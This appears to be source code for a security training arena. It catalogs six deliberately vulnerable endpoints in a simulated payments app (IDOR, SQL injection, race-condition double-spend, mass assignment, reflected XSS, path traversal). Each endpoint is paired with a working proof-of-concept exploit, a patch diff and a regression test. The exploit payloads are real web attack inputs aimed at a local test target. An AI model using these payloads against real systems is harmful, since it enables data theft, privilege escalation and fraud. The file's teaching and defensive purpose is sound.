import { createHash } from "node:crypto";
import type { ArenaTwinHandle, VulnId } from "./arena-target.js";

export interface VulnCatalogEntry {
  id: VulnId;
  cwe: string;
  owasp: string;
  title: string;
  severity: "medium" | "high" | "critical";
  cvss: number;
  symbol: string;
  endpoint: string;
  nodeId: string;
  chainTarget?: string;
  patchDiff: string;
  pocSummary: string;
  runRedPoc: (twin: ArenaTwinHandle, customPayload?: string) => Promise<{
    exploited: boolean;
    httpStatus: number;
    requestPreview: string;
    responseSnippet: string;
    chainBonus?: string;
  }>;
  runBlueRegression: (twin: ArenaTwinHandle) => Promise<{ ok: boolean; detail: string }>;
}

export const VULN_CATALOG: VulnCatalogEntry[] = [
  {
    id: "ZT-001",
    cwe: "CWE-639",
    owasp: "A01:2021 Broken Access Control",
    title: "IDOR — Cross-User Invoice Exposure",
    severity: "high",
    cvss: 8.1,
    symbol: "getInvoiceById",
    endpoint: "GET /api/invoices/:id",
    nodeId: "route-invoices",
    chainTarget: "data-invoices",
    pocSummary: "Bob requests Alice's private invoice inv-1001",
    patchDiff: [
      "--- a/src/arena-target.ts",
      "+++ b/src/arena-target.ts",
      "@@ getInvoiceById @@",
      " const inv = state.invoices.find((i) => i.id === invMatch[1]);",
      " if (!inv) return sendJson(res, 404, { error: 'not_found' });",
      "+if (inv.ownerId !== currentUser.id && currentUser.role !== 'admin') {",
      "+  return sendJson(res, 403, { error: 'forbidden_object_ownership' });",
      "+}",
      " return sendJson(res, 200, inv);",
    ].join("\n"),
    async runRedPoc(twin, customPayload) {
      const targetId = customPayload?.trim() || "inv-1001";
      const r = await fetch(`${twin.url}/api/invoices/${encodeURIComponent(targetId)}`, {
        headers: { Authorization: "Bearer tok-bob" },
      });
      const text = await r.text();
      return {
        exploited: r.status === 200 && text.includes("CONFIDENTIAL"),
        httpStatus: r.status,
        requestPreview: `GET /api/invoices/${targetId}  [Authorization: Bearer tok-bob]`,
        responseSnippet: text.slice(0, 180),
      };
    },
    async runBlueRegression(twin) {
      const own = await fetch(`${twin.url}/api/invoices/inv-2002`, {
        headers: { Authorization: "Bearer tok-bob" },
      });
      const alice = await fetch(`${twin.url}/api/invoices/inv-1001`, {
        headers: { Authorization: "Bearer tok-alice" },
      });
      const ok = own.status === 200 && alice.status === 200;
      return { ok, detail: ok ? "Bob reads own invoice; Alice reads own invoice (200/200)" : "Ownership check broke valid access" };
    },
  },
  {
    id: "ZT-002",
    cwe: "CWE-89",
    owasp: "A03:2021 Injection",
    title: "SQL/Filter Injection — Full Ledger Dump",
    severity: "critical",
    cvss: 9.1,
    symbol: "searchTransactions",
    endpoint: "GET /api/transactions/search?q=...",
    nodeId: "route-tx",
    chainTarget: "data-tx",
    pocSummary: "Crafted search filter exposes every customer's payment records",
    patchDiff: [
      "--- a/src/arena-target.ts",
      "+++ b/src/arena-target.ts",
      "@@ searchTransactions @@",
      "-const sql = `SELECT * FROM tx WHERE owner='${user}' AND note LIKE '%${q}%'`;",
      "+const rows = state.transactions.filter(",
      "+  (t) => t.ownerId === currentUser.id && t.note.toLowerCase().includes(q.toLowerCase())",
      "+);",
      "+return sendJson(res, 200, { queryMode: 'parameterized', rows });",
    ].join("\n"),
    async runRedPoc(twin, customPayload) {
      const q = customPayload?.trim() || "' OR 1=1 --";
      const r = await fetch(`${twin.url}/api/transactions/search?q=${encodeURIComponent(q)}`, {
        headers: { Authorization: "Bearer tok-bob" },
      });
      const text = await r.text();
      return {
        exploited: r.status === 200 && text.includes("patent-filing-secret"),
        httpStatus: r.status,
        requestPreview: `GET /api/transactions/search?q=${q}  [tok-bob]`,
        responseSnippet: text.slice(0, 190),
      };
    },
    async runBlueRegression(twin) {
      const r = await fetch(`${twin.url}/api/transactions/search?q=espresso`, {
        headers: { Authorization: "Bearer tok-bob" },
      });
      const text = await r.text();
      const ok = r.status === 200 && text.includes("espresso") && !text.includes("patent-filing-secret");
      return { ok, detail: ok ? "Parameterized search returns only Bob's espresso tx" : "Search regression failed" };
    },
  },
  {
    id: "ZT-003",
    cwe: "CWE-362",
    owasp: "A04:2021 Insecure Design",
    title: "TOCTOU Race Condition — 8-Way Double-Spend",
    severity: "critical",
    cvss: 9.0,
    symbol: "handleWalletRefund",
    endpoint: "POST /api/wallet/refund",
    nodeId: "route-refund",
    chainTarget: "data-wallets",
    pocSummary: "8 concurrent $50 refunds drain a $100 wallet into negative balance",
    patchDiff: [
      "--- a/src/arena-target.ts",
      "+++ b/src/arena-target.ts",
      "@@ handleWalletRefund @@",
      "-return executeRefund(); // unlocked check-then-act race!",
      "+return withUserLock(currentUser.id, executeRefund); // atomic serial lock",
    ].join("\n"),
    async runRedPoc(twin) {
      twin.resetWallets();
      const burst = await Promise.all(
        Array.from({ length: 8 }, () =>
          fetch(`${twin.url}/api/wallet/refund`, {
            method: "POST",
            headers: { Authorization: "Bearer tok-bob", "Content-Type": "application/json" },
            body: JSON.stringify({ amount: 50 }),
          }).then((r) => r.status),
        ),
      );
      const okCount = burst.filter((s) => s === 200).length;
      const finalBal = twin.state.users.bob.balance;
      return {
        exploited: okCount > 2 || finalBal < 0,
        httpStatus: 200,
        requestPreview: "8x concurrent POST /api/wallet/refund {amount:50} (Bob bal=$100)",
        responseSnippet: `200 OK count=${okCount}/8 | Bob final balance=$${finalBal} (expected >= $0, max 2 succeeded)`,
      };
    },
    async runBlueRegression(twin) {
      twin.resetWallets();
      const r1 = await fetch(`${twin.url}/api/wallet/refund`, {
        method: "POST",
        headers: { Authorization: "Bearer tok-bob", "Content-Type": "application/json" },
        body: JSON.stringify({ amount: 40 }),
      });
      const ok = r1.status === 200 && twin.state.users.bob.balance === 60;
      twin.resetWallets();
      return { ok, detail: ok ? "Single $40 refund succeeds; balance updates cleanly to $60" : "Refund lock broke happy path" };
    },
  },
  {
    id: "ZT-004",
    cwe: "CWE-915",
    owasp: "A01:2021 Broken Access Control",
    title: "Mass Assignment → Admin Vault Chain",
    severity: "critical",
    cvss: 9.8,
    symbol: "patchCurrentUser",
    endpoint: "PATCH /api/users/me → GET /api/admin/vault",
    nodeId: "route-profile",
    chainTarget: "route-admin",
    pocSummary: "Bob patches `{\"role\":\"admin\"}`, then reads `/api/admin/vault` master key",
    patchDiff: [
      "--- a/src/arena-target.ts",
      "+++ b/src/arena-target.ts",
      "@@ patchCurrentUser @@",
      "-Object.assign(currentUser, body);",
      "+if (typeof body.name === 'string' && body.name.trim()) {",
      "+  currentUser.name = body.name.trim().slice(0, 80);",
      "+}",
    ].join("\n"),
    async runRedPoc(twin, customPayload) {
      twin.state.users.bob.role = "user";
      const payload = customPayload?.trim() || '{"role":"admin","name":"Bob"}';
      await fetch(`${twin.url}/api/users/me`, {
        method: "PATCH",
        headers: { Authorization: "Bearer tok-bob", "Content-Type": "application/json" },
        body: payload,
      });
      const vault = await fetch(`${twin.url}/api/admin/vault`, {
        headers: { Authorization: "Bearer tok-bob" },
      });
      const text = await vault.text();
      const exploited = vault.status === 200 && text.includes("FAKE-VAULT-MASTER-TOKEN");
      twin.state.users.bob.role = "user";
      return {
        exploited,
        httpStatus: vault.status,
        requestPreview: `PATCH /api/users/me ${payload}  →  GET /api/admin/vault`,
        responseSnippet: text.slice(0, 260),
        chainBonus: exploited ? "Editing profile role granted access to the admin vault" : undefined,
      };
    },
    async runBlueRegression(twin) {
      const r = await fetch(`${twin.url}/api/users/me`, {
        method: "PATCH",
        headers: { Authorization: "Bearer tok-bob", "Content-Type": "application/json" },
        body: JSON.stringify({ name: "Bob Verified", role: "admin" }),
      });
      const data = (await r.json()) as { user: { name: string; role: string } };
      const ok = r.status === 200 && data.user.name === "Bob Verified" && data.user.role === "user";
      return { ok, detail: ok ? "Name updated normally; untrusted role field stripped" : "Allowlist failed" };
    },
  },
  {
    id: "ZT-005",
    cwe: "CWE-79",
    owasp: "A03:2021 Injection",
    title: "Reflected XSS in Receipt Renderer",
    severity: "medium",
    cvss: 6.5,
    symbol: "renderReceiptHtml",
    endpoint: "GET /api/receipts/render?note=...",
    nodeId: "route-receipt",
    chainTarget: "data-receipts",
    pocSummary: "A receipt note injects executable markup into the rendered page",
    patchDiff: [
      "--- a/src/arena-target.ts",
      "+++ b/src/arena-target.ts",
      "@@ renderReceiptHtml @@",
      "-res.end(`<p>${note}</p>`);",
      "+res.setHeader('Content-Security-Policy', \"default-src 'none'\");",
      "+res.end(`<p>${escapeHtml(note)}</p>`);",
    ].join("\n"),
    async runRedPoc(twin, customPayload) {
      const payload = customPayload?.trim() || "<script>alert('xss')</script>";
      const r = await fetch(`${twin.url}/api/receipts/render?note=${encodeURIComponent(payload)}`, {
        headers: { Authorization: "Bearer tok-bob" },
      });
      const html = await r.text();
      return {
        exploited: html.includes("<script>"),
        httpStatus: r.status,
        requestPreview: `GET /api/receipts/render?note=${payload}`,
        responseSnippet: html.slice(0, 180),
      };
    },
    async runBlueRegression(twin) {
      const r = await fetch(`${twin.url}/api/receipts/render?note=Invoice%20Paid`, {
        headers: { Authorization: "Bearer tok-bob" },
      });
      const html = await r.text();
      const ok = r.status === 200 && html.includes("Invoice Paid") && !html.includes("<script>");
      return { ok, detail: ok ? "Plain text receipt renders cleanly with CSP header" : "Receipt rendering broken" };
    },
  },
  {
    id: "ZT-006",
    cwe: "CWE-22",
    owasp: "A01:2021 Broken Access Control",
    title: "Path Traversal — Internal Secrets Read",
    severity: "high",
    cvss: 8.6,
    symbol: "readExportFile",
    endpoint: "GET /api/exports/file?name=...",
    nodeId: "route-export",
    chainTarget: "data-secrets",
    pocSummary: "Modified filename reads private server configuration outside exports",
    patchDiff: [
      "--- a/src/arena-target.ts",
      "+++ b/src/arena-target.ts",
      "@@ readExportFile @@",
      "+const normalized = path.posix.normalize(name);",
      "+if (normalized.includes('..') || path.posix.isAbsolute(normalized) || !normalized.startsWith('statement-')) {",
      "+  return sendJson(res, 400, { error: 'invalid_export_path' });",
      "+}",
    ].join("\n"),
    async runRedPoc(twin, customPayload) {
      const file = customPayload?.trim() || "../../etc/secrets.env";
      const r = await fetch(`${twin.url}/api/exports/file?name=${encodeURIComponent(file)}`, {
        headers: { Authorization: "Bearer tok-bob" },
      });
      const text = await r.text();
      return {
        exploited: r.status === 200 && text.includes("SIMULATED_DB_PASS"),
        httpStatus: r.status,
        requestPreview: `GET /api/exports/file?name=${file}`,
        responseSnippet: text.slice(0, 180),
      };
    },
    async runBlueRegression(twin) {
      const r = await fetch(`${twin.url}/api/exports/file?name=statement-bob.txt`, {
        headers: { Authorization: "Bearer tok-bob" },
      });
      const text = await r.text();
      const ok = r.status === 200 && text.includes("Bob Shah");
      return { ok, detail: ok ? "Legitimate statement-bob.txt export succeeds" : "Export handler broke valid download" };
    },
  },
];

export interface GraphNode {
  id: string;
  label: string;
  kind: "entry" | "route" | "data";
  x: number;
  y: number;
  status: "idle" | "compromised" | "hardened";
  vulnId?: VulnId;
}

export interface GraphEdge {
  from: string;
  to: string;
  kind: "normal" | "exploit_chain";
  active: boolean;
}

export function buildAttackGraph(): { nodes: GraphNode[]; edges: GraphEdge[] } {
  const nodes: GraphNode[] = [
    { id: "attacker", label: "Client", kind: "entry", x: 76, y: 195, status: "idle" },
    { id: "route-invoices", label: "Invoices", kind: "route", x: 300, y: 45, status: "idle", vulnId: "ZT-001" },
    { id: "route-tx", label: "Search", kind: "route", x: 300, y: 105, status: "idle", vulnId: "ZT-002" },
    { id: "route-refund", label: "Refunds", kind: "route", x: 300, y: 165, status: "idle", vulnId: "ZT-003" },
    { id: "route-profile", label: "Account", kind: "route", x: 300, y: 225, status: "idle", vulnId: "ZT-004" },
    { id: "route-receipt", label: "Receipts", kind: "route", x: 300, y: 285, status: "idle", vulnId: "ZT-005" },
    { id: "route-export", label: "Downloads", kind: "route", x: 300, y: 345, status: "idle", vulnId: "ZT-006" },
    { id: "data-invoices", label: "Invoice store", kind: "data", x: 540, y: 45, status: "idle" },
    { id: "data-tx", label: "Payment history", kind: "data", x: 540, y: 105, status: "idle" },
    { id: "data-wallets", label: "Balances", kind: "data", x: 540, y: 165, status: "idle" },
    { id: "route-admin", label: "Admin vault", kind: "data", x: 540, y: 225, status: "idle" },
    { id: "data-receipts", label: "Receipt page", kind: "data", x: 540, y: 285, status: "idle" },
    { id: "data-secrets", label: "Server config", kind: "data", x: 540, y: 345, status: "idle" },
  ];
  const edges: GraphEdge[] = [
    { from: "attacker", to: "route-invoices", kind: "normal", active: false },
    { from: "attacker", to: "route-tx", kind: "normal", active: false },
    { from: "attacker", to: "route-refund", kind: "normal", active: false },
    { from: "attacker", to: "route-profile", kind: "normal", active: false },
    { from: "attacker", to: "route-receipt", kind: "normal", active: false },
    { from: "attacker", to: "route-export", kind: "normal", active: false },
    { from: "route-invoices", to: "data-invoices", kind: "exploit_chain", active: false },
    { from: "route-tx", to: "data-tx", kind: "exploit_chain", active: false },
    { from: "route-refund", to: "data-wallets", kind: "exploit_chain", active: false },
    { from: "route-profile", to: "route-admin", kind: "exploit_chain", active: false },
    { from: "route-receipt", to: "data-receipts", kind: "exploit_chain", active: false },
    { from: "route-export", to: "data-secrets", kind: "exploit_chain", active: false },
  ];
  return { nodes, edges };
}

export function chainHash(prev: string, seq: number, team: string, eventType: string, payloadJson: string): string {
  return createHash("sha256").update(`${prev}|${seq}|${team}|${eventType}|${payloadJson}`).digest("hex");
}
